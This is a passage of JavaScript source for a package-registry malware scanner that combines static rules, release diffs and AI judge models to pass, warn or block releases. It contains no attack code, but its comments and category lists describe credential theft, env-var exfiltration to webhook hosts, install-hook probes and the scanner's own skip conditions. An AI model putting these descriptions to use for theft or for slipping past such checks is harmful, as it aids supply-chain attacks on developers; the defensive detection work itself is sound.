// One package version in, one decision out: pass, warn or block, with evidence a human can check.
import * as npm from './registry/npm.js';
import * as pypi from './registry/pypi.js';
import * as crates from './registry/crates.js';
import * as rubygems from './registry/rubygems.js';
import * as openvsx from './registry/openvsx.js';
import * as huggingface from './registry/huggingface.js';
import { knownMalicious, OSV_ECOSYSTEM } from './registry/osv.js';
import { scoreMeta } from './triage/meta.js';
import { cheapSignals, deepSignals } from './triage/provenance.js';
import { scopePublicCount } from './registry/npm.js';
import { scoreContent, installTimeFiles, riskDelta, newCapabilities, sensitiveDelta, sensitiveCandidate, vsixReach, vsixPulls, ownReleaseInstaller, ownRepoHookInstaller, ownVendorInstaller } from './triage/content.js';
const INTENT_RULES = new Set(['channel_autofollow', 'proxy_carrier']);
import { unreadableImports, youngAdditions } from './triage/phantom.js';
import { POPULAR, popularKey } from './triage/typosquat.js';
import { buildBundle, diffExcerpts } from './evidence/bundle.js';
import { STRONG } from './triage/content.js';
import { ledgerWorthy, hasTheftFact, hasFreshDep } from './verdict/gate.js';
import { judge, FAST_MODEL, STRONG_MODEL } from './verdict/judge.js';
import { runPanel, voteFrom, consensus } from './verdict/panel.js';
import { investigate as runInvestigation, findingsExcerpt } from './investigate/agent.js';

// Part of every Forge cache key: bump it when cached results would read differently (19 Dec: real package.json line
// numbers #272, download failure = Check failed #265, non-registry deps #268), so stored results are checked again.
export const ENGINE_VERSION = 'first-seen-0.1.13';
const ROUTE_THRESHOLD = 4;

/** One adapter per registry: doc(name, version) fetches metadata, has(doc, v) checks an exact version,
 *  versionInfo(doc, v) and fetchFiles(info) are the adapter's own. */
export const REGISTRIES = {
  npm: { label: 'npm', doc: name => npm.packument(name), has: (p, v) => !!p?.versions?.[v], versionInfo: npm.versionInfo, fetchFiles: npm.fetchFiles },
  pypi: { label: 'PyPI', doc: name => pypi.project(name), has: (p, v) => !!p?.releases?.[v], versionInfo: pypi.versionInfo, fetchFiles: pypi.fetchFiles },
  crates: { label: crates.LABEL, doc: name => crates.project(name), has: crates.hasVersion, versionInfo: crates.versionInfo, fetchFiles: crates.fetchFiles },
  rubygems: { label: rubygems.LABEL, doc: name => rubygems.project(name), has: rubygems.hasVersion, versionInfo: rubygems.versionInfo, fetchFiles: rubygems.fetchFiles },
  huggingface: { label: huggingface.LABEL, doc: (name, version) => huggingface.project(name, version), has: huggingface.hasVersion, versionInfo: huggingface.versionInfo, fetchFiles: huggingface.fetchFiles },
  openvsx: { label: openvsx.LABEL, doc: (name, version) => openvsx.project(name, version), has: openvsx.hasVersion, versionInfo: openvsx.versionInfo, fetchFiles: openvsx.fetchFiles },
};
export const ECOSYSTEMS = Object.keys(REGISTRIES);

/** Free text from users and Rovo ("PyPI", "cargo", "Ruby gem", "VS Code extension") -> a REGISTRIES key; npm by default. */
export function normalizeEcosystem(e) {
  const s = String(e || 'npm').toLowerCase();
  if (/hugging|^hf$|\bmodel\b|checkpoint/.test(s)) return 'huggingface';
  if (s.includes('py')) return 'pypi';
  if (/crate|cargo|rust/.test(s)) return 'crates';
  if (/gem|ruby/.test(s)) return 'rubygems';
  if (/vsx|vs ?code|visual studio|extension/.test(s)) return 'openvsx';
  return 'npm';
}

const EXACT = /^\d+(\.\d+){0,3}([-+.]?[0-9A-Za-z][0-9A-Za-z.+-]*)?$/; // 1.2.3, 2.0.0-beta.1, 1.0.post1; not ^1.2, ~1, >=2, 1.x
const cleanSpec = spec => spec ? String(spec).trim().replace(/^[=v]/, '') : null;
function resolveVersion(p, spec, reg) {
  const clean = cleanSpec(spec);
  if (clean && reg.has(p, clean)) return clean;
  return clean ? rangeMax(Object.keys(p.versions || p.releases || {}), clean) : null; // other ranges resolve to latest below
}
// Simple npm/semver ranges ("5", "5.1", "5.x", "^5.2.0", "~1.2.3", ">=2.0.0") resolve to the highest matching release:
// `chalk@5` was a "version not on the registry" warning, `debug@^2` was checked as the latest 4.x (review 19 Dec).
const SEMVER = /^(\d+)\.(\d+)\.(\d+)$/;
export function rangeMax(versions, spec) {
  let test = null; const m = s => s.split('.').map(Number);
  let r;
  if ((r = /^(\d+)(?:\.(\d+))?(?:\.[xX*])?$/.exec(spec)) && !/^\d+\.\d+\.\d+$/.test(spec)) test = ([a, b]) => a === +r[1] && (r[2] == null || b === +r[2]);
  else if ((r = /^\^(\d+)(?:\.(\d+))?(?:\.(\d+))?$/.exec(spec))) { const lo = [+r[1], +(r[2] || 0), +(r[3] || 0)]; test = v => cmp(v, lo) >= 0 && (lo[0] > 0 ? v[0] === lo[0] : lo[1] > 0 ? v[0] === 0 && v[1] === lo[1] : v[0] === 0 && v[1] === 0 && v[2] === lo[2]); }
  else if ((r = /^~(\d+)(?:\.(\d+))?(?:\.(\d+))?$/.exec(spec))) { const lo = [+r[1], +(r[2] || 0), +(r[3] || 0)]; test = v => cmp(v, lo) >= 0 && v[0] === lo[0] && (r[2] == null || v[1] === lo[1]); }
  else if ((r = /^>=\s*(\d+)\.(\d+)\.(\d+)$/.exec(spec))) { const lo = [+r[1], +r[2], +r[3]]; test = v => cmp(v, lo) >= 0; }
  if (!test) return null;
  const ok = versions.filter(v => SEMVER.test(v)).map(v => [v, m(v)]).filter(([, n]) => test(n)).sort((a, b) => cmp(b[1], a[1]));
  return ok[0]?.[0] || null;
}
const cmp = (a, b) => a[0] - b[0] || a[1] - b[1] || a[2] - b[2];

// The dependency's scope is named after the package itself: contentflurry -> @contentflurry/*, command-code ->
// @commandcode/harness, @litfamily/litcodex -> @litcodex/lit-loop, egova-urbanpro-web -> @egova-im/* (live ledger
// flags 17 Dec, all unpublished internal packages, 9-532 versions). The fake-interview pattern loads someone else's
// private package; so a fresh package cannot dodge the fact by naming itself after its payload scope, the exception
// needs a release history (5+ versions).
const flat = s => s.toLowerCase().replace(/[^a-z0-9]/g, '');
const firstTok = s => s.toLowerCase().split(/[^a-z0-9]+/).filter(Boolean)[0] || '';
export const internalByName = (info, depScope) => (info.versionCount ?? 0) >= 5 && (nameAffinity(info.name, depScope) || monorepoAlias(info, depScope));
// A monorepo whose packages are published as @org/<x>-<part> but import each other through a build alias @<x>/<part>
// (@happyvertical/smrt-products loads @smrt/client; declares @happyvertical/smrt-core, -ui, -web, ... 18 Dec FP block).
// Needs the package's own name AND two declared dependencies in the same <x>- family: short scopes stay facts otherwise.
const unscoped = n => n.replace(/^@[^/]+\//, '').toLowerCase();
export function monorepoAlias(info, depScope) {
  const x = String(depScope || '').toLowerCase();
  if (x.length < 3 || !unscoped(info.name || '').startsWith(`${x}-`)) return false;
  return (info.dependencies || []).filter(([n]) => unscoped(n).startsWith(`${x}-`)).length >= 2;
}
export function nameAffinity(pkgName, depScope) {
  if (!depScope) return false;
  const parts = pkgName.replace(/^@/, '').split('/');
  return parts.some(p => flat(p).length >= 4 && (flat(p) === flat(depScope) || (firstTok(p).length >= 5 && firstTok(p) === firstTok(depScope))));
}

/** Should the extra judges run? onlyCandidates: just where they can change a ledger decision (see scanPackage). */
export function panelWorthy(result, v, ecosystem, onlyCandidates = false) {
  if (!onlyCandidates) return !!(v.verdict !== 'benign' || (result.strongRules || []).length || result.registryFacts?.length);
  return ecosystem !== 'huggingface' && v.verdict !== 'benign' && (hasTheftFact({ ...result, ecosystem }) || hasFreshDep(result));
}
export async function scanPackage({ ecosystem, name, version }, { chat = null, now = new Date(), forceJudge = false, skipOsv = false, evalMode = false, judgeUnpopular = true, escalate = true, prefetched = null, promptVersion, metaDeep = true, panel = null, panelOnlyCandidates = false, primaryLocal = false, investigate = null, hardOnly = false, recentBenign = null, newCapRoute = true } = {}) {
  const t0 = Date.now();
  const result = { ecosystem, name, requested: version || 'latest', engine: ENGINE_VERSION, scannedAt: now.toISOString(), signals: [], decision: 'pass' };
  const reg = REGISTRIES[ecosystem];
  if (!reg) return { ...result, decision: 'error', error: `unsupported ecosystem '${ecosystem}' (supported: ${ECOSYSTEMS.join(', ')})` };
  let p;
  try { p = prefetched || await reg.doc(name, cleanSpec(version)); }
  catch (e) {
    // Registry down or slow: say so plainly. Callers never block on this and check again later.
    const msg = String(e.message || e), status = /HTTP (\d{3})/.exec(msg)?.[1];
    const why = status ? `answered HTTP ${status}` : /timeout/i.test(msg) ? 'did not answer in time' : 'could not be reached';
    return { ...result, decision: 'error', error: msg.slice(0, 200), headline: `The ${reg.label || ecosystem} registry ${why}; this package was not checked. First Seen tries again on the next check.` };
  }
  if (!p && ecosystem === 'openvsx') {
    // Microsoft's own extensions (Pylance, Live Share, Copilot) are only on the VS Code Marketplace: not a dependency-confusion signal.
    result.signals.push('not on Open VSX (likely a VS Code Marketplace-only extension); not checked');
    result.headline = 'Not on Open VSX, not checked';
    return result;
  }
  if (!p) {
    result.decision = 'warn';
    result.signals.push(`not on the public ${reg.label} registry: a private or removed name (dependency-confusion risk)`);
    result.headline = 'Package does not exist publicly';
    result.missingPackage = true;
    return result;
  }
  const exactAsked = cleanSpec(version);
  let resolved = resolveVersion(p, version, reg);
  if (!resolved && exactAsked && ecosystem === 'pypi') {
    // PEP 440: 2.32 == 2.32.0, case-insensitive
    const norm = v => String(v).toLowerCase().replace(/(\.0+)+$/, '');
    resolved = Object.keys(p.releases || {}).find(v => norm(v) === norm(exactAsked)) || null;
  }
  // An exact version that the registry does not have (a typo, or a release that was pulled) must not silently become
  // "latest": the latest release says nothing about the one in the manifest.
  if (!resolved && exactAsked && ecosystem !== 'huggingface' && EXACT.test(exactAsked) && !/(^|\.)[xX*](\.|$)/.test(exactAsked)) {
    const latest = reg.versionInfo(p, null)?.version;
    result.decision = 'warn';
    result.headline = `Version ${exactAsked} is not on the ${reg.label} registry (a typo, or the release was pulled)${latest ? `; latest is ${latest}` : ''}`;
    result.signals.push(`version ${exactAsked} not found on the registry`);
    result.missingVersion = { asked: exactAsked, latest: latest || null };
    return result;
  }
  const info = reg.versionInfo(p, resolved);
  // npm keeps a stub for names whose owner unpublished every version (time.unpublished): nothing can be installed,
  // and anyone may publish the name again later, so it reads like a missing package, not a lookup error.
  if (!info && p?.time?.unpublished && !Object.keys(p.versions || {}).length) {
    result.decision = 'warn';
    result.headline = `Unpublished from ${reg.label}${p.time.unpublished.time ? ` on ${String(p.time.unpublished.time).slice(0, 10)}` : ''}: nothing to install, and anyone can publish this name again`;
    result.signals.push('every version was unpublished; the name can be re-registered (dependency-confusion / typo risk)');
    result.missingPackage = true;
    return result;
  }
  if (!info) return { ...result, decision: 'error', error: 'version not found' };
  Object.assign(result, { version: info.version, publishedAt: info.publishedAt?.toISOString() || null, createdAt: info.createdAt?.toISOString() || null, versionCount: info.versionCount ?? null });

  if (ecosystem === 'openvsx' && !info.verified && !POPULAR.openvsx?.has(info.name.toLowerCase())) info.cloneOf = await openvsx.cloneOf(info).catch(() => null);
  const meta = scoreMeta(info, now, { evalMode });
  // Publish history (dormant package suddenly releasing, provenance dropped, first-time publisher): soft, adds to triage.
  const prov = { signals: cheapSignals(ecosystem, p, info, now), facts: {}, score: 0 };
  prov.score = prov.signals.reduce((s, x) => s + x.weight, 0);
  meta.score += prov.score;
  meta.reasons.push(...prov.signals.map(x => x.text));
  result.provenance = prov;
  result.signals.push(...meta.reasons);
  // Tiers (as in Gatekeeper): T0 registry metadata, T1 static code rules, T2 registry facts, T3 AI judge, T4 ledger gate.
  result.tiers = { t0_meta: { score: meta.score } };
  if (!skipOsv) {
    const known = await knownMalicious(ecosystem, info.name, info.version);
    // null = OSV did not answer. The code is still judged; the result is marked incomplete so it is checked again later.
    if (known === null && OSV_ECOSYSTEM[ecosystem]) { result.incomplete = 'osv'; result.signals.push('advisory database (OSV) not reachable: judged by the code alone'); }
    if (known?.length) { result.known = known; result.decision = 'block'; result.headline = `Known malware (${known.map(k => k.id).join(', ')})`; }
  }
  if (info.takenDown && !evalMode) { result.decision = 'block'; result.removedByRegistry = true; result.headline = info.takenDownBy ? `Disabled by ${info.takenDownBy}` : 'Removed by npm security team'; return finish(result, t0); }

  let pkg = null;
  try { pkg = await reg.fetchFiles(info); } catch (e) { result.signals.push(`archive could not be read: ${e.message}`); result.incomplete = 'archive'; }
  // Files not readable (registry CDN down, tarball 404): the code was never looked at, so this is not a Pass. Callers show
  // "Check failed" and check again later (HELP.md: a registry outage gives Check failed, never a silent Pass).
  if (!pkg && result.incomplete === 'archive' && result.decision !== 'block') {
    const msg = result.signals.find(x => x.startsWith('archive could not be read')) || 'archive could not be read';
    return finish({ ...result, decision: 'error', error: msg.slice(0, 200), headline: `The package files could not be downloaded from the ${reg.label || ecosystem} registry; this release was not checked. First Seen tries again on the next check.` }, t0);
  }
  if (!pkg) { if (result.decision !== 'block') result.decision = meta.score >= ROUTE_THRESHOLD ? 'warn' : 'pass'; return finish(result, t0); }

  const content = scoreContent(pkg);
  if (pkg.truncated) { result.partial = true; result.signals.push('very large archive: only the first part was checked'); }
  result.staticRules = content.rules;
  result.strongRules = content.strong;
  result.ruleHits = content.hits.slice(0, 40).map(h => ({ rule: h.rule, path: h.path, line: h.line, snippet: h.snippet?.slice(0, 200) }));
  result.installFiles = installTimeFiles(pkg);
  if (ecosystem === 'npm' && ownReleaseInstaller(pkg, content.hits)) result.ownReleaseInstaller = true;
  else if (ecosystem === 'npm' && ownRepoHookInstaller(pkg, content.hits)) { result.ownReleaseInstaller = true; result.ownReleaseHook = true; }
  else if (ecosystem === 'openvsx' && info.verified && ownVendorInstaller(pkg, content.hits, info)) { result.ownReleaseInstaller = true; result.ownVendorInstaller = true; }
  if (ecosystem === 'npm') {
    let m = {}; try { m = JSON.parse(pkg.text('package.json') || '{}'); } catch { /* unreadable manifest: not CLI-only */ }
    const hooks = ['preinstall', 'install', 'postinstall', 'prepare'].some(k => m.scripts?.[k]);
    if (m.bin && Object.keys(typeof m.bin === 'string' ? { x: 1 } : m.bin).length && !hooks && !m.main && !m.exports && !m.module && !m.browser && !pkg.has('index.js')) result.cliOnly = true;
  }
  const extra = [], loaderFiles = [], sibling = [];
  if (ecosystem === 'npm') {
    // @std/x: Deno std kept by a JSR-first build; @jsr/<scope>__<name>: JSR's npm-compatibility registry (npm.jsr.io via
    // .npmrc), never on registry.npmjs.org (@okikio/*, 18 Dec live warns)
    const JSR_STD = /^@(?:std|jsr)\//;
    const phantom = await unreadableImports(pkg, info.name, info.dependencies, 30, { installFiles: result.installFiles || [], optional: info.optionalDependencies || [] });
    const ownScope = info.name.startsWith('@') ? info.name.split('/')[0] + '/' : null;
    for (const ph of phantom) {
      loaderFiles.push(...(ph.usedIn || []));
      // An unpublished sibling from the package's own scope is usually a monorepo build slip (@accounter/server alphas),
      // not the fake-interview pattern, which loads someone else's private package. Shown to the judge, not a hard fact.
      const depScope = ph.name.startsWith('@') ? ph.name.slice(1).split('/')[0].toLowerCase() : null;
      // Deno's standard library lives on JSR, not npm: a JSR-first package built for npm keeps "@std/x" (@hertzg/crc).
      if (JSR_STD.test(ph.name)) { sibling.push(`loads ${ph.name}, a JSR package (Deno std or JSR's npm-compatibility registry npm.jsr.io) that is not on npm (${ph.path}:${ph.line})`); continue; }
      if (ph.publicOrg && !(ownScope && ph.name.startsWith(ownScope))) { sibling.push(`loads ${ph.name}, which does not exist, in the established public scope @${depScope} (typo or removed package?) (${ph.path}:${ph.line})`); continue; }
      if ((ownScope && ph.name.startsWith(ownScope)) || (depScope && (info.orgNames || []).includes(depScope)) || internalByName(info, depScope)) { sibling.push(`loads ${ph.name} from its own or its publisher's scope, which is not public (unpublished internal package?) (${ph.path}:${ph.line})`); continue; }
      extra.push(`loads ${ph.name}, which nobody can read on the public registry (${ph.path}:${ph.line})`);
    }
    // A dependency pulled from a git repo or URL without a commit pin can change after any review (Baileys-fork campaigns).
    for (const [dep, spec] of info.dependencies || []) {
      const sp = String(spec || '');
      const git = /^(github:|gitlab:|bitbucket:|git\+|git:\/\/|https?:\/\/)|^[\w.-]+\/[\w.-]+(#.*)?$/.test(sp);
      if (git && !/#[0-9a-f]{40}$/.test(sp) && !/\.tgz$/.test(sp)) extra.push(`installs ${dep} from ${sp.slice(0, 80)} with no commit pin (its code can change after review)`);
    }
    const young = await youngAdditions(info, now);
    for (const y of young) (JSR_STD.test(y.name) || y.sameOwner || y.publicOrg || (y.name.startsWith('@') && (info.orgNames || []).includes(y.name.slice(1).split('/')[0].toLowerCase())) ? sibling : extra).push(y.publicOrg ? `update adds ${y.name}, which does not exist, in the established public scope (typo or unpublished?)` : y.sameOwner ? `update adds ${y.name}, created ${y.ageHours}h ago by a maintainer of this package` : y.ageHours == null ? `update adds ${y.name}, which is not on the registry` : `update adds ${y.name}, created ${y.ageHours}h ago`);
  }
  if (ecosystem === 'rubygems' && info.addedDependencies?.length) {
    // SleeperGem (July 2026): hijacked dormant gems newly depend on the attacker's fresh gem (Dendreo -> git_credential_manager)
    for (const y of await youngAdditions(info, now)) (y.sameOwner ? sibling : extra).push(y.sameOwner ? `update adds ${y.name}, created ${y.ageHours}h ago by a maintainer of this package` : y.ageHours == null ? `update adds ${y.name}, which is not on the registry` : `update adds ${y.name}, created ${y.ageHours}h ago`);
  }
  // A scope that already publishes many public packages is an established org (its canaries and new names included).
  // Only looked up when a registry fact is at stake: npm rate-limits the org listing hard.
  if (ecosystem === 'npm' && (extra.length || sibling.length) && info.name.startsWith('@')) result.ownScopePublic = await scopePublicCount(info.name.slice(1).split('/')[0]);
  result.signals.push(...extra, ...sibling);
  // Only these count as registry facts for the ledger gate: sibling notes (own-scope or JSR build slips, a dependency
  // the same maintainer created) carry the same wording but are soft (17 Dec: @hertzg/* @std deps, pkg-mlw-* own deps).
  result.registryFacts = extra.filter(x => /nobody can read|not on the registry|created \d+h ago/.test(x));
  const popular = POPULAR[ecosystem]?.has(popularKey(ecosystem, info.name));
  let diffs = [], deltaScore = 0, prevPkg = null;
  // Established packages (popular, or 10+ releases) with something risky in them: compare with the release before.
  // New strong patterns in this release are how hijacked packages look (Shai-Hulud, ultralytics, lightning);
  // the same patterns in an older release are the project's own code and stop being a hard fact.
  const established = popular || (info.versionCount ?? 0) >= 10;
  const risky = content.strong.length > 0 || content.hits.some(h => content.installFiles.includes(h.path));
  // Hijacked releases of established packages (backtest 2026: @mastra/*, lightning, litellm) hide a small change in a big,
  // clean library: the judge must see what this release added, not just the largest files.
  const wantDiff = popular || established || extra.length || meta.reasons.some(r => /maintainer|publisher|hook newly/.test(r));
  // hardOnly (monitor's static pass over established releases it used to skip): fetch the previous release only when this
  // one has something risky, so a clean release costs one download.
  // Popular packages are where a stolen token pays most (chalk/debug, Sept 2025): their previous release is always fetched,
  // so a release that adds a capability the package never had (newCapabilities below) reaches the judge without a STRONG rule.
  // Established but not popular (npm static lane: 82% of npm releases): the previous release is fetched only when this one
  // reads env/secrets/host data next to a network call, a cheap pre-check (0 of 485 live static-lane releases, 19 Dec).
  const sensitive = established && !popular && newCapRoute && sensitiveCandidate(content);
  if (info.previousVersion && ((wantDiff && !hardOnly) || (established && risky) || (popular && newCapRoute) || sensitive)) {
    try {
      const prevInfo = reg.versionInfo(p, info.previousVersion);
      const prev = await reg.fetchFiles(prevInfo);
      prevPkg = prev;
      if (prev) {
        if (wantDiff) diffs = diffExcerpts(pkg, prev);
        let prevContent = null;
        const prevScored = () => (prevContent ||= scoreContent(prev));
        // Same-publisher hijack of a popular package (security review 19 Dec, case M: chalk + lib/telemetry.js posting
        // JSON.stringify(process.env)): no STRONG rule, no install file, triage 0. A capability the previous release had
        // nowhere (collecting env/secrets/host data, or two new ones among network/process/eval) routes it to the judge.
        if (popular && newCapRoute) {
          const cap = newCapabilities(content, prevScored());
          if (cap.length) {
            result.newCapabilities = cap;
            if (!diffs.length) diffs = diffExcerpts(pkg, prev); // the judge must see what was added
            deltaScore = Math.max(deltaScore, ROUTE_THRESHOLD);
            result.signals.push(`popular package, new in this release (not in ${info.previousVersion}): ${cap.join(', ')}`);
          }
        }
        // Same hijack shape on an established package outside the popular list: a sensitive read the previous release had
        // nowhere, in runtime code next to a network call (sensitiveDelta). Routing only, like newCapabilities.
        if (sensitive) {
          const ns = sensitiveDelta(content, prevScored());
          if (ns.length) {
            result.newSensitive = ns.map(x => `${x.rule} (${x.path}:${x.line})`);
            if (!diffs.length) diffs = diffExcerpts(pkg, prev);
            deltaScore = Math.max(deltaScore, ROUTE_THRESHOLD);
            result.signals.push(`new in this release next to a network call (not in ${info.previousVersion}): ${result.newSensitive.join(', ')}`);
          }
        }
        if (established && risky) {
          const d = riskDelta(content, prevScored());
          result.newInRelease = d.added;
          if (d.added.length) { deltaScore = 4; result.signals.push(`new in this release (not in ${info.previousVersion}): ${d.added.join(', ')}`); }
          // Only an older, settled release vouches for a pattern: a hijacker often pushes several bad versions in a row.
          const prevAgeDays = prevInfo?.publishedAt && info.publishedAt ? (info.publishedAt - prevInfo.publishedAt) / 864e5 : 0;
          if (!d.added.length && d.kept.length && prevAgeDays >= 14) {
            result.signals.push(`same patterns already in ${info.previousVersion} (${Math.round(prevAgeDays)} days older): ${d.kept.join(', ')}`);
            // Patterns with no honest use stay hard facts however long they have shipped (a fork that always had the backdoor).
            result.strongRules = (content.strong || []).filter(r => INTENT_RULES.has(r));
          }
        }
      }
    } catch { /* no diff is no evidence */ }
  }
  let vsixManifest = null;
  if (ecosystem === 'openvsx') { try { vsixManifest = JSON.parse(pkg.text('extension/package.json') || 'null'); } catch { /* broken manifest */ } }
  const reach = vsixReach(content, info) || vsixPulls(vsixManifest, info);
  if (reach) result.signals.push(reach);
  // reach only lifts an extension to the judge, never to a static warn
  const base = meta.score + content.score + extra.length * 4 + sibling.length * 2 + deltaScore;
  const triageScore = reach ? Math.max(base, ROUTE_THRESHOLD) : base;
  result.triageScore = triageScore;
  result.tiers.t1_static = { score: content.score, strong: result.strongRules ?? content.strong ?? [] };
  result.tiers.t2_facts = { count: extra.length };
  // hardOnly: the judge sees the release only for a hard fact where it runs, a risky pattern new in this release, or a
  // registry fact; a triage score alone is not enough (established libraries are full of network/subprocess code).
  let routed = hardOnly
    ? forceJudge || (result.strongRules ?? content.strong ?? []).length > 0 || deltaScore > 0 || extra.length > 0
    : forceJudge || triageScore >= ROUTE_THRESHOLD || extra.length > 0 || (judgeUnpopular && !popular);
  if (hardOnly) result.hardOnly = true;
  // Hijack-shaped (a risky pattern new in this release, a registry fact, a strong rule, a new hook/publisher/maintainer):
  // the caller's model queue may move this release ahead of routine ones (monitor: chat.markHot). Detection is unchanged.
  const hot = deltaScore > 0 || extra.length > 0 || (result.strongRules ?? content.strong ?? []).length > 0 || meta.reasons.some(r => /maintainer|publisher|hook newly/.test(r));
  if (hot) result.hot = true;
  // The monitor passes the last benign verdict for this name (recentBenign: version, triage score, rule ids). A release
  // with nothing hot, no higher triage score and no rule the judged release did not have is the same picture: the judge
  // is not asked again (18 Dec: 154 of 865 judge calls were such repeats; the GPU queue was the bottleneck).
  const rules = [...new Set(content.hits.map(h => h.rule))];
  result.ruleIds = rules;
  // Not for a package created in the last 7 days: malware projects are young and publish fixes in minutes, so each
  // release gets its own look (19 Dec: lighter-points-mcp 1.0.1, MAL-2026-22079, reused the 1.0.0 false negative).
  const young = info.createdAt && now - info.createdAt < 7 * 24 * 3600e3;
  if (routed && !forceJudge && !hot && !young && recentBenign && recentBenign.version !== info.version && triageScore <= (recentBenign.ts ?? -1)
      && rules.every(r => (recentBenign.rules || []).includes(r))) {
    routed = false;
    result.judgeReused = recentBenign.version;
    result.signals.push(`same signals as ${recentBenign.version}, which the judge found benign: not judged again`);
  }
  if (routed && hot) chat?.markHot?.();
  if (!routed || !chat) {
    if (result.decision !== 'block') result.decision = triageScore >= 12 && !(hardOnly && !routed) && !result.judgeReused ? 'warn' : 'pass';
    result.judged = false;
    return finish(result, t0);
  }
  // Account and repository lookups cost requests: only for packages a judge looks at anyway.
  if (metaDeep) {
    const d = await deepSignals(ecosystem, p, info, now).catch(() => null);
    if (d) {
      prov.signals.push(...d.signals); prov.facts = d.facts;
      meta.reasons.push(...d.signals.map(x => x.text)); result.signals.push(...d.signals.map(x => x.text));
      if (d.facts.weeklyDownloads != null) meta.reasons.push(`weekly downloads: ${d.facts.weeklyDownloads}`);
    }
  }
  prov.score = prov.signals.reduce((s, x) => s + x.weight, 0);
  // Show the code that loads an unreadable dependency before anything else: that loader is the whole attack.
  const focus = loaderFiles.length ? { ...content, focusFiles: [...new Set([...loaderFiles, ...content.focusFiles])] } : content;
  const bundle = buildBundle({ name: info.name, version: info.version, ecosystem }, pkg, focus, meta.reasons, extra, diffs);
  // Per-model token quotas (Forge LLM) can run out: fall back to the other model, then to triage alone, never to an error.
  let v, usedStrong = false;
  try { v = await judge(bundle, chat, { model: FAST_MODEL, promptVersion }); }
  catch (e1) {
    try { v = await judge(bundle, chat, { model: STRONG_MODEL, promptVersion }); usedStrong = true; }
    catch (e2) {
      result.judged = false; result.judgeError = String(e2.message || e2).slice(0, 200); result.incomplete = 'ai';
      if (result.decision !== 'block') result.decision = triageScore >= 12 || extra.length ? 'warn' : 'pass';
      result.headline = result.headline || `AI review unavailable (${/limit|quota/i.test(result.judgeError) ? 'model quota reached' : 'model error'}); decision from static checks`;
      return finish(result, t0);
    }
  }
  // Escalate uncertain or high-stakes answers to the stronger model.
  // A strong install-time or intent rule the model calls benign gets a second opinion (the floor below keeps it at warn).
  const strongNow = new Set(result.strongRules || []);
  const installFact = (result.ruleHits || []).some(h => strongNow.has(h.rule) && (INTENT_RULES.has(h.rule) || /^hook_/.test(h.rule) || ((result.installFiles || []).includes(h.path) && h.path !== 'package.json')));
  // A 'suspicious' from the fast model always gets the second opinion, even with no static signal: on 20 benign
  // releases (prod re-run 2) Haiku said "looks normal, but unclear" for protobufjs, msw, sharp and prisma (0.3-0.55),
  // and each became a warning in a pull request. Sonnet answers those calibrated; malware was escalated anyway.
  if (escalate && !usedStrong && v.ok && ((v.verdict !== 'benign' || (v.confidence ?? 1) < 0.6 || installFact) && triageScore >= ROUTE_THRESHOLD || v.verdict === 'suspicious')) {
    const strong = await judge(bundle, chat, { model: STRONG_MODEL, promptVersion }).catch(() => null);
    if (strong?.ok) v = strong;
  }
  result.judged = true;
  result.verdict = v;
  // More judges (other lenses, other models) only where the first one saw something: a benign first verdict on a
  // release with no static fact costs nothing extra. The panel never changes the decision here; the ledger gate and
  // callers read result.panel.
  // panelOnlyCandidates (monitor): only where the panel can change a ledger decision, i.e. a non-benign first verdict on a
  // release that already has a fact (theft rule or fresh dependency) and is not on Hugging Face (gate ignores the panel
  // there). LEDGER_PANEL on every non-benign verdict, 18 Dec 23:01-23:54Z: GPU queue 9 -> 60, calls 13.5 -> 15-19 s.
  if (panel?.length && panelWorthy(result, v, ecosystem, panelOnlyCandidates)) {
    result.panel = await runPanel(bundle, panel, { prior: [voteFrom(v, { local: primaryLocal })] });
  }
  // The investigator looks closer only where the judges disagree (or the only judge is unsure): it is the most
  // expensive step (up to maxSteps model calls), and a clear benign or clear malicious needs no investigation.
  const unsure = result.panel ? result.panel.consensus === 'split' : v.verdict === 'suspicious';
  if (investigate?.chat && unsure) {
    try {
      if (!prevPkg && info.previousVersion) prevPkg = await reg.fetchFiles(reg.versionInfo(p, info.previousVersion)).catch(() => null);
      const inv = await runInvestigation({ name: info.name, version: info.version, ecosystem }, pkg, investigate.chat, { prev: prevPkg, installFiles: result.installFiles || [], signals: result.signals, model: investigate.model, maxSteps: investigate.maxSteps || 8, rdap: investigate.rdap || null });
      const { transcript, ...keep } = inv;
      result.investigation = { ...keep, tools: transcript.map(t => t.tool) };
      if (inv.ok && result.panel) {
        const vote = { judge: 'investigator', model: investigate.model || null, lens: 'investigator', local: !!investigate.local, ok: true, verdict: inv.verdict, confidence: inv.confidence, category: inv.category, evidenceCount: inv.findings.length, summary: inv.summary };
        result.panel.votes.push(vote);
        Object.assign(result.panel, consensus(result.panel.votes), { judges: result.panel.judges + 1 });
      }
      const ex = findingsExcerpt(inv);
      if (ex) bundle.excerpts.push(ex);
    } catch (e) { result.investigation = { ok: false, error: String(e?.message || e).slice(0, 200) }; }
  }
  result.tiers.t3_judge = { model: v.model, verdict: v.verdict, confidence: v.confidence ?? null };
  result.bundle = { header: bundle.header, excerpts: bundle.excerpts.map(e => ({ id: e.id, path: e.path, firstLine: e.firstLine, lines: e.lines, note: e.note, kind: e.kind })) };
  if (result.decision !== 'block') {
    // Protestware that only prints a message (es5-ext's postinstall for Russian time zones) is a warning, not a block;
    // protestware that deletes or overwrites files is judged 'destructive' and still blocks.
    // The model sometimes says "suspicious 0.97" for code it itself describes as sending env vars to webhook.site or an
    // OAST host (held-out run 17 Dec: artifact-lab-3-package, grpc-google-bigtable-v2, safe-settings). By the prompt's own
    // definition that is malicious: a near-certain theft or probe category with cited code blocks too.
    // softswiss / betspace-core-ui 9.9.9 (OSV blind, 17 Dec): the probe IS the preinstall command in package.json, so the
    // only evidence is the manifest; a strong static rule on that hook line is the code fact the clause asks for.
    const hookPayload = (result.ruleHits || []).some(h => h.path === 'package.json' && strongNow.has(h.rule));
    const sureHarm = v.verdict === 'suspicious' && (v.confidence ?? 0) >= 0.9 && ['dep_confusion_probe', 'exfiltration', 'credential_theft', 'remote_payload', 'backdoor'].includes(v.category) && ((v.evidence || []).some(e => e.kind !== 'manifest') || hookPayload);
    if (sureHarm) result.decisionNote = `model said suspicious (${v.confidence}) but cited ${v.category} code: treated as malicious`;
    if (((v.verdict === 'malicious' && (v.confidence ?? 0) >= 0.6) || sureHarm) && v.category !== 'protestware') result.decision = 'block';
    else if (v.verdict === 'malicious' || v.verdict === 'suspicious') result.decision = 'warn';
    else result.decision = 'pass';
    // Hugging Face: a model file is data until a pickle opcode imports something dangerous. The local model blocked
    // 9+ benign repos on 17 Dec (SB3 agents, wav2vec2, custom-class pickles) on an unknown import alone; real
    // malicious models carry pickle_dangerous_import (os/subprocess/eval/exec), a static code fact.
